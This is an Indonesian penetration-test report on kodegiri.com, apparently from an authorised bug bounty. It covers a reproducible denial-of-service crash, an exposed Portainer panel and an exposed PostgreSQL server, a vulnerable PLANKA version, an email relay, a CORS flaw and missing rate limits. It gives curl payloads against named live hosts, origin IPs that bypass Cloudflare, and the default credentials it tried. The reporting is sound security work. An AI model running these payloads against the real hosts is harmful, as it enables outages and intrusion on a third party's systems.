# Laporan Temuan Keamanan - kodegiri.com

Tanggal: 12 Desember 2026
Target: kodegiri.com dan subdomain (in-scope)
Tester: authorized bug bounty / red team

## Ringkasan
Ditemukan 1 kerentanan yang sudah terbukti (unauthenticated Denial of Service pada API AMI) plus beberapa kesalahan konfigurasi infrastruktur berisiko tinggi yang terbuka langsung ke internet (Portainer management panel dengan CVE critical, dan PostgreSQL untuk auth/SSO), serta satu komponen versi rentan (PLANKA 2.1.1). Beberapa jalur ke RCE/ATO penuh butuh kredensial/akun yang belum tersedia, tetapi eksposur yang ditemukan sudah cukup untuk eskalasi oleh penyerang lain.

---

## Temuan 1 (HIGH) - Unauthenticated Denial of Service via object injection pada /api/auth/login (ami.kodegiri.com)

Severity: High
CVSS 3.1: 7.5 (AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H)
CWE: CWE-400 (Uncontrolled Resource Consumption), CWE-248 (Uncaught Exception)

### Deskripsi
Endpoint login menerima body JSON. Jika field `email` dikirim sebagai object JSON (bukan string), handler backend melempar uncaught error dan proses Node.js crash. Selama proses mati, SEMUA endpoint API (bukan cuma login) mengembalikan `404 page not found` / `502 Bad Gateway`. Proses auto-restart ~3-4 detik kemudian, jadi penyerang bisa mengirim ulang request ini terus-menerus untuk mempertahankan outage.

### Bukti / Langkah Reproduksi
Baseline:
```
curl.exe -s -o NUL -w "%{http_code}\n" https://ami.kodegiri.com/api/config
# 200
curl.exe -s -o NUL -w "%{http_code}\n" -X POST https://ami.kodegiri.com/api/auth/login -H "Content-Type: application/json" --data-binary "{\"email\":\"\",\"password\":\"\"}"
# 400
```

Payload (simpan ke file `p.json` supaya quote tidak rusak di PowerShell):
```
{"email":{"$ne":null},"password":"x"}
```
Kirim:
```
curl.exe -s -o NUL -w "%{http_code}\n" -X POST https://ami.kodegiri.com/api/auth/login -H "Content-Type: application/json" --data-binary "@p.json"
# 502 Bad Gateway  (backend crash)
```
Sesaat setelahnya (semua API down):
```
curl.exe -s -o NUL -w "%{http_code}\n" https://ami.kodegiri.com/api/config      # 404 (backend mati)
curl.exe -s -o NUL -w "%{http_code}\n" -X POST https://ami.kodegiri.com/api/auth/login -H "Content-Type: application/json" --data-binary "{\"email\":\"\",\"password\":\"\"}"   # 404
```
Hasil pengukuran otomatis (polling per detik):
```
BASELINE /api/config: 200
BASELINE login: 400
SENDING crash payload... -> 502
t+1s  config=404  login=404
t+2s  config=404  login=404
t+3s  config=404  login=404
t+4s  config=200  login=400   <- recovered
```
Reproducible 3x. Payload `{"email":{"$eq":"admin@kodegiri.com"},"password":"x"}` juga memicu crash. Payload email sebagai string normal (termasuk SQLi `' OR '1'='1`) TIDAK crash (artinya crash khusus tipe object, bukan SQLi).

### Dampak
Penyerang tanpa autentikasi dapat menjatuhkan seluruh API AMI (chatbot, dashboard, auth, dsb) berulang kali -> gangguan layanan produksi. Satu request = ~3-4 detik downtime; request berulang = outage berkelanjutan.

### Rekomendasi
- Validasi tipe input: pastikan `email`/`password` bertipe string (mis. `typeof req.body.email !== 'string'` -> 400) sebelum dipakai.
- Bungkus handler async dengan try/catch dan pasang `process.on('unhandledRejection')`/error middleware agar satu input invalid tidak mematikan proses.
- Rate limit endpoint login.

---

## Temuan 2 (HIGH/CRITICAL RISK) - Portainer Business Edition 2.45.4 terbuka ke internet dengan CVE critical

Severity: High/Critical (risk)
Lokasi: http://103.129.148.218:9000 (origin IP AMI, bypass Cloudflare)

### Deskripsi
Portainer Business Edition 2.45.4 (panel manajemen Docker) dapat diakses langsung via IP origin (bukan lewat hostname/Cloudflare). Versi 2.45.4 sudah ketinggalan; rilis security terbaru 2.45.5 (9 Des 2026) memperbaiki beberapa CVE critical/high yang ADA di 2.45.4:
- GHSA-4hp9-chvp-3rxc (CRITICAL, CWE-94): user standar -> RCE sebagai root di server Portainer via Compose `provider`. Fixed 2.45.5.
- GHSA-pr27-8822-32hh (CRITICAL): `returnUrl` -> admin takeover. Fixed 2.45.5.
- GHSA-8567-mhj7-v28r (CRITICAL, 9.1): impersonasi Edge endpoint tanpa login saat EdgeID blank. Fixed 2.45.5.
- GHSA-26fw-3r96-m725 (HIGH): `/browse` alias -> baca/tulis file host sebagai root (butuh user standar).
Semua memerlukan akun atau precondition tertentu, tetapi panel admin Docker yang rentan dan terbuka ke internet adalah target bernilai tinggi: sekali dapat kredensial (brute force/credential reuse/bocor), langsung RCE host.

### Bukti
```
curl.exe -s http://103.129.148.218:9000/api/system/status
# {"Version":"2.45.4","InstanceID":"e803957a-5d4d-45be-a90e-7195e9240631"}
curl.exe -s -o NUL -w "%{http_code}\n" http://103.129.148.218:9000/api/users/admin/check
# 204  (admin sudah terinisialisasi)
curl.exe -s http://103.129.148.218:9000/api/settings/public
# {"AuthenticationMethod":1, ... "RequiresSetupToken":false ...}
```
Note: percobaan `/api/users/admin/init` -> 409 "An administrator user already exists" (tidak bisa ambil alih lewat init).

### Dampak
Eksposur panel orkestrasi Docker ke internet (melewati WAF Cloudflare). Jika kredensial diperoleh, penyerang dapat menjalankan container, membaca env/secret (JWT secret, DB, API key), dan RCE host.

### Rekomendasi
- Upgrade Portainer ke 2.45.5 (atau 3.2.0) segera.
- Tutup port 9000 dari internet; batasi ke VPN/jump host; jangan bypass Cloudflare untuk panel admin.

---

## Temuan 3 (HIGH) - PostgreSQL terbuka ke internet pada origin auth/SSO

Severity: High
Lokasi: 139.59.244.26:5432 (host yang juga melayani management.kodegiri.com, project.kodegiri.com, hiring.kodegiri.com)

### Deskripsi
Port 5432 (PostgreSQL) terbuka ke publik. Server merespons handshake dan meminta autentikasi MD5 (artinya benar-benar PostgreSQL yang reachable, bukan port nyasar). Kredensial default (`postgres/postgres`, `postgres/password`, `admin/admin`, `sso/sso`, dll) gagal, sehingga belum terbukti breach, tetapi DB auth/SSO yang terbuka ke internet memungkinkan brute force/credential stuffing; jika password lemah/bocor -> dump seluruh user/session.

### Bukti
- Scan port: 22, 80, 443, 5432 OPEN pada 139.59.244.26.
- Handshake PostgreSQL: server membalas `R` AuthenticationMD5Password (salt acak), lalu `FATAL: password authentication failed for user "postgres"` saat password salah.
- Reverse proxy di host yang sama melayani Host `management.kodegiri.com` (302 /login), `project.kodegiri.com` (PLANKA), `hiring.kodegiri.com`.

### Dampak
Permukaan serangan langsung ke database autentikasi. Jika kredensial diperoleh, penyerang mendapat data user/session SSO -> ATO massal.

### Rekomendasi
- Tutup 5432 dari internet (firewall/security group).
- Rotasi kredensial DB, audit akses.

---

## Temuan 4 (HIGH, butuh akun) - PLANKA 2.1.1 path traversal (GHSA-8jqr-gh78-qjp7)

Severity: High (jika ada akun)
Lokasi: https://project.kodegiri.com (versi 2.1.1, /api/bootstrap)

### Deskripsi
PLANKA 2.1.1 rentan path traversal pada static route ber-JWT (`/user-avatars/*`, `/background-images/*`, `/favicons/*`) -> user terautentikasi bisa membaca file arbitrer yang bisa dibaca proses PLANKA (termasuk `.env`/config yang memuat SECRET_KEY & kredensial DB). Diperbaiki di 2.2.1 (security release). Sumber: GHSA-8jqr-gh78-qjp7.
Catatan: route memverifikasi cookie `accessToken` (signature saja). Kami sudah coba forge JWT dengan secret contoh (`notsecretkey`, dll) -> semua 401, jadi secret instance ini bukan default. Eksploitasi penuh butuh akun valid.

### Bukti versi
```
curl.exe -s https://project.kodegiri.com/api/bootstrap
# {"item":{...,"version":"2.1.1"}}
```
Route tanpa token:
```
curl.exe -s -o NUL -w "%{http_code}\n" https://project.kodegiri.com/user-avatars/test.png
# 401 Unauthorized
```

### Rekomendasi
Upgrade PLANKA ke >= 2.2.1 (sebaiknya 2.3.1). Pastikan `SECRET_KEY` kuat dan unik.

---

## Temuan 5 (LOW) - Stack trace / internal path disclosure (ami.kodegiri.com)

Kirim body JSON rusak ke `/api/walkthrough` -> server membalas stack trace lengkap (path `/app/node_modules/...`, versi Node, dsb). Tidak berdampak langsung, tapi membantu penyerang memetakan internal. Rekomendasi: matikan stack trace di production.

---

## Catatan tambahan
- Origin IP 103.129.148.218 dan 139.59.244.26 dapat diakses langsung (bypass Cloudflare). Ini memperluas permukaan serangan (WAF bisa dilewati).
- SSO `sso.kodegiri.com` (Go) mengembalikan 404 untuk semua path termasuk `/oidc/auth`; tombol "Login by Kodegiri SSO" di management mengarah ke endpoint yang tidak tersedia -> login SSO tampak rusak dari internet (availability). Perlu dicek apakah SSO hanya internal.
- WordPress, CRM (Innoclapps), management (Laravel), hiring (VRMS) semuanya butuh autentikasi dan tampak di-harden (dotfiles 403, REST sensitif 401).

## Temuan 6 (MEDIUM) - Unauthenticated Email Relay / Branded Spoofing (ami.kodegiri.com)

Endpoint publik `POST /api/walkthrough` mengirim email dari `no-reply@kodegiri.com` (via Brevo) ke alamat yang dikirim penyerang, dengan subject/isi yang dipengaruhi input, tanpa autentikasi/rate limit. Terbukti: kirim `{"name":"QA Relay","email":"<inbox uji>","company":"QA Victim Corp",...}` -> HTTP 200, dan dalam <10 detik inbox menerima email resmi ber-brand Kodegiri (From no-reply@kodegiri.com). Dampak: phishing/social engineering dari domain resmi + spam/kuota abuse. (HTML body meng-escape name/company, jadi bukan HTML injection.)

## Temuan 7 (MEDIUM) - User Enumeration via Password Reset (CRM crm.kodegiri.com)

`POST /password/email` membedakan respons: email terdaftar -> HTTP 200 `{"message":"We have emailed your password reset link!"}`; email tidak ada -> HTTP 422 `{"message":"We can't find a user with that email address."}`. Contoh terkonfirmasi valid: `admin@kodegiri.com`. Burst 8 request tanpa 429 (tidak ada rate limit). Dampak: enumerasi akun karyawan/admin -> phishing/credential stuffing/reset-email bombing. (Perlu CSRF dari `/sanctum/csrf-cookie`.)

## Temuan 8 (MEDIUM / HIGH) - CORS Misconfiguration (crm.kodegiri.com)

Seluruh API CRM merefleksikan Origin apa pun (termasuk `null`) dengan `Access-Control-Allow-Credentials: true`, dan preflight merefleksikan semua method (GET/POST/PUT/PATCH/DELETE). Bukti: `GET /api/contacts` + `Origin: https://evil9x7q.example` -> `Access-Control-Allow-Origin: https://evil9x7q.example` + `Allow-Credentials: true`. Cookie session `SameSite=Lax` memitigasi fetch lintas-site murni, tetapi semua `*.kodegiri.com` adalah same-site -> XSS/subdomain-takeover di subdomain mana pun memungkinkan baca/tulis data CRM (latent High).

## Temuan 9 (LOW/MEDIUM) - Tidak Ada Rate Limiting

- CRM login: 20x percobaan, 20x `422`, tidak ada `429` -> brute force/credential stuffing.
- CRM `/password/email`: 8x cepat, tidak ada `429` -> reset-email bombing (dikombinasikan dengan enumeration).
- AMI `/api/walkthrough`: 4x cepat semua `200` -> email relay tanpa batas.
- Catatan: AMI `/api/auth/login` punya rate limit 15 menit/IP (bypass `X-Forwarded-For` gagal).

## Temuan 10 (MEDIUM) - Clickjacking pada AMI

`ami.kodegiri.com` tidak mengirim `X-Frame-Options` maupun CSP `frame-ancestors` (dan tanpa HSTS). Halaman berhasil di-embed di iframe penyerang. Karena token disimpan di localStorage (bukan cookie), bagi user yang sudah login halaman di iframe tetap terautentikasi -> blind clickjacking pada aksi sensitif (chat/agent/knowledge base). Bukti: `09_clickjacking.png`.

## Temuan 11 & 12 (LOW) - DMARC p=none + Missing HSTS

- DMARC `v=DMARC1; p=none` (tidak enforcing) + SPF `~all`; DKIM Brevo aktif. Email spoofing `From: *@kodegiri.com` tidak ditolak -> mempermudah phishing (didukung Temuan 6 email relay).
- `crm`, `ami`, `project` tidak mengirim HSTS (management/hiring punya).

## Validasi & PoC Screenshot
Semua temuan divalidasi ulang secara live pada 12 Des 2026 (lihat `poc_screenshots/`):
- `01_ami_dos.png`  - bukti DoS: baseline 200/400 -> payload object -> 502 -> poll t+1..t+3 semua 404 -> t+4 pulih. Direproduksi via curl.exe DAN Python urllib (2 stack HTTP independen).
- `02_portainer.png` - bukti Portainer BE 2.45.4 di :9000 (system/status, admin/check=204, settings/public) + mapping CVE critical fixed di 2.45.5.
- `03_postgres.png` - bukti handshake PostgreSQL (SSLRequest=N, auth type 5=MD5, FATAL auth failed) + port scan 22/80/443/5432 OPEN.
- `04_planka.png` - bukti /api/bootstrap version=2.1.1 (persis versi rentan) + static route tanpa token = 401 + advisory GHSA-8jqr-gh78-qjp7 (fixed 2.2.1).
- `05_email_relay.png` - bukti email relay: request tanpa auth + email diterima dari no-reply@kodegiri.com ke inbox uji.
- `06_crm_enum.png` - bukti user enumeration CRM: admin@kodegiri.com=200 vs random=422, burst tanpa 429.
- `07_crm_cors.png` - bukti CORS reflect any origin (+null) + credentials + semua method.
- `08_ratelimit.png` - bukti tidak ada rate limit (CRM login/reset, AMI walkthrough).
- `09_clickjacking.png` - halaman AMI berhasil di-embed di iframe penyerang (tanpa XFO/CSP).
- `live_portainer_ui.png`, `live_portainer_status.png`, `live_planka_bootstrap.png`, `live_planka_401.png` - screenshot browser live dari endpoint terkait.

## Status
Temuan 1 tervalidasi penuh (High). Temuan 2-4 adalah eksposur/komponen rentan berisiko tinggi; eskalasi ke RCE/ATO penuh terhalang kebutuhan kredensial/akun yang belum diperoleh saat pengujian.
